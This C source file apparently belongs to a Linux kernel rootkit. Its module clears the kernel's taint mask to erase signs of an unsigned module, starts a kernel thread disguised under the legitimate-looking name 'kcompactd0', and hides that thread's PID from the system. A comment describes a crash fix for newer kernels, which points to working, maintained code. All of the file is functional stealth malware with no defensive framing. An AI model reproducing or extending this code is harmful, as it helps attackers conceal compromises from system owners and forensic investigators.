#include "../include/core.h"
#include "../include/reset_tainted.h"
#include "../include/hidden_pids.h"
#include "../ftrace/hook_helper.h"

#define RESET_THREAD_NAME "kcompactd0"

static struct task_struct *cleaner_thread = NULL;
static unsigned int *taint_mask_ptr = NULL;

static notrace void reset_taint_mask(void) {
    if (taint_mask_ptr && *taint_mask_ptr != 0)
        *taint_mask_ptr = 0;
}

static notrace int zt_thread(void *data) {
    reset_taint_mask();

    /* v7 (6.1 fix): the thread used to return immediately, which freed
     * task->kthread while our module kept the task_struct pointer. A
     * later kthread_stop() then dereferenced NULL and oopsed the rmmod
     * path. Stay resident until told to stop. */
    while (!kthread_should_stop()) {
        set_current_state(TASK_INTERRUPTIBLE);
        schedule_timeout(HZ * 30);
    }
    __set_current_state(TASK_RUNNING);
    return 0;
}

notrace int reset_tainted_init(void) {
    taint_mask_ptr = (unsigned int *)resolve_sym("tainted_mask");
    if (!taint_mask_ptr)
        return 0;  /* graceful: symbol may not be in kallsyms on Ubuntu 6.8 */

    cleaner_thread = kthread_run(zt_thread, NULL, RESET_THREAD_NAME);
    if (IS_ERR(cleaner_thread)) {
        long e = PTR_ERR(cleaner_thread);
        cleaner_thread = NULL;
        return (int)e;
    }

    add_hidden_pid(cleaner_thread->pid);

    return 0;
}

notrace void reset_tainted_exit(void) {
    if (cleaner_thread && !IS_ERR(cleaner_thread)) {
        kthread_stop(cleaner_thread);
        cleaner_thread = NULL;
    }
}
